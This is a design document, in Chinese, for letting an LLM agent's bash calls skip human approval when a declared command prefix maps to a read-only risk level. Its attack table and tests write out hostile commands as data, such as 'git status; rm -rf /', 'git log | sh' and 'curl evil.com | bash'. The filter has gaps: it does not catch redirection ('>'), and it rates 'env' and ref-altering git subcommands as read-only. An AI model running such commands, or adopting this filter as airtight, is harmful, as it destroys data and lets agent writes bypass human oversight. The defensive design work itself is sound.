# Phase 2: bash `prefix` 参数 + `resolve_risk` 回调

## 目标

在正常 ReAct 模式中消除高频只读 shell 命令的审批摩擦。

核心思路：将 `ToolDefinition` 的 `risk` 从单一静态值变为 **静态默认值 + 可选动态解析回调**。bash 工具注册时附带一个 `resolve_risk` 回调，LLM 调用 bash 时通过 `prefix` 参数声明命令意图，回调在运行时解析出精确风险等级。

---

## 变更清单

| # | 文件 | 操作 |
|---|---|---|
| 1 | `austere/core/tools/providers/base.py` | 修改，`ToolDefinition` 新增 `resolve_risk` 字段 |
| 2 | `austere/core/tools/providers/local.py` | 修改，`register()` 新增 `resolve_risk` 参数 |
| 3 | `austere/core/tools/executor.py` | 修改，`_enrich_invocation()` 调用 `resolve_risk` |
| 4 | `austere/core/tools/execution/command_risk.py` | 新建，`PREFIX_RISK_MAP` + 验证函数 + bash 适配回调 |
| 5 | `austere/core/tools/execution/provider.py` | 修改，bash/shell 注册传入回调，schema 新增 `prefix` |
| 6 | `austere/core/agents/plannable_react.py` | 修改，`ReadOnlyPlanningProvider.list()` 排除动态风险工具 |
| 7 | `tests/test_command_risk.py` | 新建，~12 个测试用例 |

代码量约 180 行，零新增依赖。

---

## 核心机制

### `resolve_risk` 回调签名

```python
Callable[[dict[str, Any]], RiskLevel | None]
```

- 入参：工具调用的 `arguments` 字典（例如 `{"command": "git status", "prefix": "git status", ...}`）
- 返回：解析出的 `RiskLevel`，或 `None` 表示"回退到静态默认值"

回调是纯函数——不依赖 `ToolInvocation` 的其他字段（`node_id`, `run_id` 等），可以独立测试。

### 三步验证管道

```
LLM 调用 bash(command="git status --porcelain", prefix="git status", ...)
    ↓
_resolve_bash_risk(arguments)
    ↓ 提取 command + prefix
    ↓
Step 1: command.strip().startswith(prefix.strip())
    → "git status --porcelain".startswith("git status") → True ✓
    → startswith 失败 → 回退 RUNS_CODE
    ↓
Step 2: _is_simple_command(command)
    → 正则检查 shell 元字符: ; & | $ ` ( ) { } \n
    → 无元字符 ✓
    → 有元字符 → 回退 RUNS_CODE
    ↓
Step 3: PREFIX_RISK_MAP.get(prefix.strip())
    → "git status" → RiskLevel.READS_FS ✓
    → 不在表中 → 回退 RUNS_CODE
    ↓
返回 RiskLevel.READS_FS
    ↓
_enrich_invocation(): invocation.risk = READS_FS
    ↓
PolicySet.decide(): READS_FS 不匹配 REQUIRE_APPROVAL → ALLOW
    ↓
零审批，直接执行
```

---

## 分层架构变更

### 层 1: `ToolDefinition`（`providers/base.py`）

```python
from collections.abc import Callable

@dataclass(frozen=True)
class ToolDefinition:
    name: str
    description: str
    schema: dict[str, Any]
    risk: RiskLevel = RiskLevel.SAFE
    provider: str = ""
    metadata: dict[str, Any] = field(default_factory=dict)
    # 新增：动态风险解析回调。返回 None 表示回退到静态 risk。
    # 回调应仅依赖 arguments dict，不应有副作用或外部依赖。
    resolve_risk: Callable[[dict[str, Any]], RiskLevel | None] | None = None
```

**设计决策**：

- **入参只传 `arguments` 而非 `ToolInvocation`**：避免 `base.py` ↔ `invocation.py` 循环导入。当前及可预见的动态风险场景都不需要 `node_id` / `run_id`。
- **`None` 回退语义**：回调显式返回 `None` 表示"我放弃决策，用静态 risk"。这区分了"回调工作但没匹配到"和"回调发生了错误"（后者也被静默处理为回退）。
- **`frozen=True` 兼容**：callable 对象是 hashable（by identity），`resolve_risk` 在 `__init__` 中赋值，后续尝试修改会触发 `FrozenInstanceError`。
- **序列化安全**：`ToolDefinition` 不进入 snapshot 或 SQLite（AGENTS.md: "Do not serialize ... into snapshots"），回调不会触及持久化。

### 层 2: `LocalToolProvider.register()`（`providers/local.py`）

```python
def register(
    self,
    name: str,
    description: str,
    parameters: dict[str, Any],
    func: Callable[..., Any],
    *,
    risk: RiskLevel = RiskLevel.SAFE,
    preview: Callable[..., ToolPreview] | None = None,
    preflight: Callable[..., ToolPreflight] | None = None,
    resolve_risk: Callable[[dict[str, Any]], RiskLevel | None] | None = None,  # 新增
) -> None:
    self._definitions[name] = ToolDefinition(
        name=name, description=description, schema=parameters,
        risk=risk, provider=self.provider_name,
        resolve_risk=resolve_risk,  # 透传
    )
```

默认 `None`，所有现有调用方零影响。

### 层 3: `ToolExecutor._enrich_invocation()`（`executor.py`）

```python
def _enrich_invocation(self, invocation: ToolInvocation) -> ToolInvocation:
    definition = self.definition(invocation.tool_name)
    if not definition:
        return invocation
    risk = definition.risk
    if definition.resolve_risk is not None:
        try:
            resolved = definition.resolve_risk(invocation.arguments)
            if resolved is not None:
                risk = resolved
        except Exception:
            pass  # 回调异常 → 静默回退到静态 risk
    return replace(invocation, risk=risk, provider=definition.provider)
```

**关键保护**：

- `try/except` 包裹回调调用。回调永远不能成为工具调用链的故障点。
- executor 不 import `command_risk` 模块——通过 `resolve_risk` 回调实现完全解耦。

### 层 4: `ReadOnlyPlanningProvider.list()`（`plannable_react.py`）

```python
class ReadOnlyPlanningProvider(ToolProvider):
    def list(self) -> list[ToolDefinition]:
        return [
            d for d in self.provider.list()
            if d.risk in _PLAN_ALLOWED_RISKS
            and d.resolve_risk is None           # 排除动态风险工具
        ]
```

**语义**：如果工具注册者声明了 `resolve_risk`，意味着"这个工具的风险在某些参数组合下可能变化，不在注册时完全已知"。计划模式依赖静态风险分类来保证写保护，因此这类工具不应在计划模式的工具列表中显示。

Phase 1 的专用 git 工具（无 `resolve_risk`，纯 `READS_FS`）不受影响——计划模式中 git 观察需求完全由它们满足。

### 层 5: `PolicySet.decide()` — 不受影响

策略层消费 `invocation.risk`（已被回调覆盖），不读取 `definition.risk`。零改动。

---

## `command_risk.py` 实现

文件：`austere/core/tools/execution/command_risk.py`

### PREFIX_RISK_MAP

```python
from austere.core.tools.providers.base import RiskLevel

PREFIX_RISK_MAP: dict[str, RiskLevel] = {
    # ── git read-only ──
    "git status":       RiskLevel.READS_FS,
    "git log":          RiskLevel.READS_FS,
    "git diff":         RiskLevel.READS_FS,
    "git show":         RiskLevel.READS_FS,
    "git branch":       RiskLevel.READS_FS,
    "git tag":          RiskLevel.READS_FS,
    "git remote":       RiskLevel.READS_FS,
    "git stash list":   RiskLevel.READS_FS,
    "git reflog":       RiskLevel.READS_FS,
    "git blame":        RiskLevel.READS_FS,
    "git describe":     RiskLevel.READS_FS,
    "git shortlog":     RiskLevel.READS_FS,
    "git ls-files":     RiskLevel.READS_FS,
    "git rev-parse":    RiskLevel.READS_FS,
    "git rev-list":     RiskLevel.READS_FS,
    "git for-each-ref": RiskLevel.READS_FS,
    "git config --get": RiskLevel.READS_FS,
    "git config --list":RiskLevel.READS_FS,

    # ── git writes ──
    "git add":          RiskLevel.WRITES_FS,
    "git commit":       RiskLevel.WRITES_FS,
    "git reset":        RiskLevel.WRITES_FS,
    "git checkout":     RiskLevel.WRITES_FS,
    "git switch":       RiskLevel.WRITES_FS,
    "git restore":      RiskLevel.WRITES_FS,
    "git merge":        RiskLevel.WRITES_FS,
    "git rebase":       RiskLevel.WRITES_FS,
    "git stash":        RiskLevel.WRITES_FS,
    "git clean":        RiskLevel.WRITES_FS,
    "git rm":           RiskLevel.WRITES_FS,
    "git mv":           RiskLevel.WRITES_FS,
    "git cherry-pick":  RiskLevel.WRITES_FS,
    "git revert":       RiskLevel.WRITES_FS,
    "git init":         RiskLevel.WRITES_FS,
    "git config":       RiskLevel.WRITES_FS,

    # ── git network ──
    "git push":         RiskLevel.NETWORK,
    "git pull":         RiskLevel.NETWORK,
    "git fetch":        RiskLevel.NETWORK,
    "git clone":        RiskLevel.NETWORK,

    # ── Python read-only ──
    "pip list":         RiskLevel.READS_FS,
    "pip show":         RiskLevel.READS_FS,
    "python --version": RiskLevel.SAFE,

    # ── Python writes / code execution ──
    "python -c":        RiskLevel.RUNS_CODE,
    "pip install":      RiskLevel.NETWORK,

    # ── Node ──
    "node --version":   RiskLevel.SAFE,
    "npm list":         RiskLevel.READS_FS,
    "npm --version":    RiskLevel.SAFE,
    "npm install":      RiskLevel.NETWORK,
    "npm test":         RiskLevel.RUNS_CODE,

    # ── Docker read-only ──
    "docker ps":        RiskLevel.READS_FS,
    "docker images":    RiskLevel.READS_FS,
    "docker info":      RiskLevel.READS_FS,
    "docker --version": RiskLevel.SAFE,

    # ── System info ──
    "uname":            RiskLevel.SAFE,
    "whoami":           RiskLevel.SAFE,
    "pwd":              RiskLevel.SAFE,
    "which":            RiskLevel.SAFE,
    "env":              RiskLevel.READS_FS,
    "echo":             RiskLevel.SAFE,
}
```

**注意**：
- `"git config --get"` 和 `"git config --list"` 独立条目确保只读 config 查询（`git config user.name` 会匹配 `"git config --get"` 吗？不会——LLM 必须精确填写 `prefix="git config --get"`。如果 LLM 填的是 `"git config"` 则匹配 `"git config"` 的 WRITES_FS 条目，保险）
- `"git config"` 为 WRITES_FS——如果 LLM 不填 prefix 或填了不精确的 prefix，安全网生效
- git 条目与 Phase 1 工具共享——Phase 1 上线后 LLM 应优先使用 `git_status()` 等专用工具，映射表中的条目作为降级安全网

### 验证函数

```python
import re

_SHELL_METACHAR_RE = re.compile(r'[;&|`$(){}\n]')

def _is_simple_command(command: str) -> bool:
    """Return True if the command contains no shell metacharacters.
    
    Metacharacters: ; & | ` $ ( ) { } \n
    
    Commands with metacharacters are structurally unsafe for risk downgrade
    because a simple prefix check cannot guarantee the entire command's
    behavior. Such commands retain their static default risk.
    """
    return _SHELL_METACHAR_RE.search(command) is None
```

**为什么阻截管道命令**：`git log --oneline | head -3` 被 `|` 拦截。LLM 需要学会"想免审批就别用管道"。实践中 Agent 会自然适应——要么用 `git_log` 专用工具（JSON 输出自带截断），要么先用不带管道的 bash 调用拿到完整输出再自行推理截断。

### `resolve_command_risk`

```python
def resolve_command_risk(command: str, prefix: str | None) -> RiskLevel | None:
    """Resolve a dynamic risk level from a shell command and its declared prefix.
    
    Three-step validation pipeline:
    1. Prefix must be a literal prefix of the command
    2. Command must contain no shell metacharacters
    3. Prefix must exist in PREFIX_RISK_MAP
    
    Returns None if any step fails — caller should fall back to the tool's
    static default risk.
    """
    if not prefix or not prefix.strip():
        return None
    if not command or not command.strip():
        return None
    
    cmd = command.strip()
    pfx = prefix.strip()
    
    # Step 1: literal prefix match
    if not cmd.startswith(pfx):
        return None
    
    # Step 2: structural safety
    if not _is_simple_command(cmd):
        return None
    
    # Step 3: lookup
    return PREFIX_RISK_MAP.get(pfx)
```

### bash 适配回调

```python
def _resolve_bash_risk(arguments: dict[str, Any]) -> RiskLevel | None:
    """Adapter: extract command/prefix from bash invocation arguments."""
    return resolve_command_risk(
        command=str(arguments.get("command", "")),
        prefix=arguments.get("prefix"),
    )
```

---

## bash 注册变更（`execution/provider.py`）

### Schema 新增 `prefix` 字段

在 `_execution_schema()` 返回的 `properties` 中新增：

```python
"prefix": {
    "type": "string",
    "description": (
        "Optional command prefix for risk-based approval reduction. "
        "Must be an exact word-for-word prefix of the command. "
        "If the command starts with this prefix AND contains no shell "
        "metacharacters (;, &&, ||, |, $, `, etc.), the system may "
        "auto-approve it based on a built-in risk table. "
        "Example: command='git status --porcelain=v2', prefix='git status'. "
        "If omitted or unmatched, the command runs with default approval rules."
    ),
},
```

### 注册

```python
# posix 路径
provider.register(
    "bash",
    "...",
    _execution_schema(),
    toolset.bash,
    risk=RiskLevel.RUNS_CODE,              # 静态默认：最坏情况
    resolve_risk=_resolve_bash_risk,       # 动态解析：可能降级
)

# Windows 路径同理
provider.register(
    "shell",
    "...",
    _execution_schema(),
    toolset.shell,
    risk=RiskLevel.RUNS_CODE,
    resolve_risk=_resolve_bash_risk,
)
```

**注意**：`bash_output` 和 `bash_kill` 不添加 `resolve_risk`——它们不执行任意命令，风险固定不变。

---

## 攻击面穷举

| 攻击尝试 | prefix | command | 验证结果 |
|---|---|---|---|
| 命令注入 (semicolon) | `git status` | `git status; rm -rf /` | Step 2: `;` 元字符 → 回退 RUNS_CODE |
| 逻辑链 (&&) | `git status` | `git status && curl evil` | Step 2: `&&` 含 `&` → 回退 |
| 管道 (pipe) | `git log` | `git log \| sh` | Step 2: `\|` 元字符 → 回退 |
| 命令替换 ($(...)) | `git status` | `git status $(rm -rf /)` | Step 2: `$` 元字符 → 回退 |
| 反引号 | `git status` | `` git status `evil` `` | Step 2: `` ` `` 元字符 → 回退 |
| 换行注入 | `git status` | `git status\nevil` | Step 2: `\n` 换行 → 回退 |
| 花括号扩展 | `echo` | `echo {a,b}` | Step 2: `{` 元字符 → 回退 |
| 前缀不匹配 | `git status` | `git push --force` | Step 1: startswith 失败 → 回退 |
| 前缀欺诈 | `git status` | `git  status` (双空格) | Step 1: startswith 失败 → 回退 |
| 前缀欺诈 | `git` | `git push --force` | Step 3: `"git"` 不在映射表 → 回退 |
| 合法参数 | `git status` | `git status --porcelain=v2 -u` | ✅ 全部通过 → READS_FS |
| 合法长命令 | `git log` | `git log --oneline --graph -20` | ✅ 全部通过 → READS_FS |
| 合法 git commit | `git commit` | `git commit -m "msg"` | ✅ 映射为 WRITES_FS → 仍需审批 |
| 合法 npm test | `npm test` | `npm test -- --verbose` | ✅ 映射为 RUNS_CODE → 仍需审批 |

---

## 事件链（正常路径）

```
LLM 推理: "我需要看看当前仓库的状态"
  ↓
LLM → tools: bash(
    command="git status --porcelain=v2 --branch",
    prefix="git status",
    explanation="Check working tree status before staging files"
)
  ↓
ToolExecutor._enrich_invocation():
    → definition.resolve_risk 不是 None
    → 调用 _resolve_bash_risk({"command": "...", "prefix": "git status"})
    → resolve_command_risk()
        → Step 1: startswith ✓
        → Step 2: _is_simple_command ✓
        → Step 3: PREFIX_RISK_MAP["git status"] → READS_FS
    → risk = READS_FS
  ↓
invocation.risk = READS_FS
  ↓
PolicySet.decide():
    → Rule: risks={WRITES_FS, RUNS_CODE, NETWORK, DANGEROUS}
    → READS_FS 不匹配 → 返回 ALLOW
  ↓
直接执行，零审批，无弹窗
```

---

## 事件链（降级路径）

```
LLM 推理: "我需要 push 到远程"
  ↓
LLM → tools: bash(
    command="git push origin master",
    prefix="git push",
    explanation="Push commits to remote repository"
)
  ↓
ToolExecutor._enrich_invocation():
    → resolve_command_risk()
        → Step 3: PREFIX_RISK_MAP["git push"] → NETWORK
    → risk = NETWORK
  ↓
PolicySet.decide():
    → Rule: risks={..., NETWORK, ...}
    → NETWORK 匹配 → REQUIRE_APPROVAL
  ↓
弹出审批对话框，用户确认后执行
```

---

## 与 `_check_blocked` 的关系

现有的 hard red line blocklist（`mkfs`, `dd if=`, `sudo`, `mount` 等）是完全独立的安全层，在 bash 函数体内部、命令执行前运行。它与风险分类完全解耦。

即使动态风险将某条命令分类为 `READS_FS`，如果命令包含 `dd if=/dev/zero of=/dev/sda`，blocklist 仍在执行前拒绝它。这提供了纵深防御。

但 blocklist 不覆盖非破坏性的恶意操作（`git push --force`、`curl evil.com | bash`、`npm publish`）。这些依赖 risk → 审批链路。PREFIX_RISK_MAP 中这些命令的条目保证了正确的风险分类。

---

## 与 Phase 1 的关系

| 场景 | Phase 1 行为 | Phase 2 影响 |
|---|---|---|
| Agent 查 git 状态 | `git_status()` → READS_FS → 零审批 + JSON | 无影响——专用工具优先级更高 |
| Agent 手动 `/bash git status` | `bash` → RUNS_CODE → 弹审批 | ✅ `bash(prefix="git status")` → READS_FS → 零审批 |
| Agent 查 pip 包 | `bash(pip list)` → RUNS_CODE → 弹审批 | ✅ `bash(prefix="pip list")` → READS_FS → 零审批 |
| Agent git commit | `bash(git commit)` → 弹审批 | `bash(prefix="git commit")` → WRITES_FS → 仍需审批（行为不变） |
| 计划模式 git 观察 | `git_status()` 可用 | Phase 2 不引入 bash 到计划模式 |

Phase 2 不会让 bash 进入计划模式——`resolve_risk is not None` 的工具被 `ReadOnlyPlanningProvider.list()` 排除。

---

## 测试策略

文件：`tests/test_command_risk.py`

### 纯函数测试（`resolve_command_risk` / `_is_simple_command`）

| 测试 | 验证点 |
|---|---|
| `test_git_status_prefix_maps_to_reads_fs` | `command="git status --porcelain", prefix="git status"` → READS_FS |
| `test_semicolon_injection_returns_none` | `command="git status; evil", prefix="git status"` → None |
| `test_and_and_injection_returns_none` | `command="git status && evil", prefix="git status"` → None |
| `test_pipe_injection_returns_none` | `command="git log \| evil", prefix="git log"` → None |
| `test_dollar_injection_returns_none` | `command="git status $(evil)", prefix="git status"` → None |
| `test_prefix_mismatch_returns_none` | `command="git push", prefix="git status"` → None |
| `test_empty_prefix_returns_none` | `prefix=""` → None |
| `test_pip_list_maps_to_reads_fs` | `command="pip list", prefix="pip list"` → READS_FS |
| `test_uname_maps_to_safe` | `command="uname -a", prefix="uname"` → SAFE |
| `test_unknown_prefix_returns_none` | `prefix="obscure-cmd"` → None |
| `test_no_prefix_returns_none` | 无 prefix 参数 → None |

### 集成测试

| 测试 | 验证点 |
|---|---|
| `test_bash_tool_definition_has_resolve_risk` | `build_git_provider` 注册后，bash 的 `ToolDefinition.resolve_risk` 非 None |

---

## 验收标准

```bash
# 1. 纯函数测试
uv run pytest tests/test_command_risk.py -v

# 2. 全量回归（确保 ToolDefinition/executor 改动不破坏现有行为）
uv run pytest

# 3. 静态检查
uv run ruff check .

# 4. 手动验证
uv run python -c "
from austere.core.tools.execution.command_risk import resolve_command_risk
# 正常路径
r = resolve_command_risk('git status --porcelain=v2', 'git status')
assert r is not None and r.value == 'reads_fs', f'expected reads_fs, got {r}'
print('git status →', r)
# 注入拦截
assert resolve_command_risk('git status; evil', 'git status') is None
print('; injection blocked ✓')
# 未匹配回退
assert resolve_command_risk('git mysterious', 'git mysterious') is None
print('unknown prefix → None ✓')
print('All manual checks passed.')
"
```

---

## 设计决策总结

| 决策 | 理由 |
|---|---|
| `resolve_risk` 为 `Callable` 而非藏在 metadata | 类型安全，executor 零耦合，计划模式可基于 `is not None` 做静态排除 |
| 入参为 `arguments: dict` 而非 `ToolInvocation` | 避免循环导入，当前需求不需要 invocation 的其他字段 |
| 回调在 `ToolDefinition` 上而非 `ToolProvider` 上 | 风险是工具定义的一等属性，与 name/schema/risk 同级 |
| 回调异常静默回退 | 风险回调永远不能阻塞工具调用链 |
| 管道命令被元字符 check 拦截 | 安全优先。无法用 prefix 安全分类的复合命令走默认审批 |
| 计划模式排除有 `resolve_risk` 的工具 | 计划模式的安全模型依赖静态分类 |
| `PREFIX_RISK_MAP` 是 plain dict | 纯数据驱动。加一行即可扩展，无需改代码 |
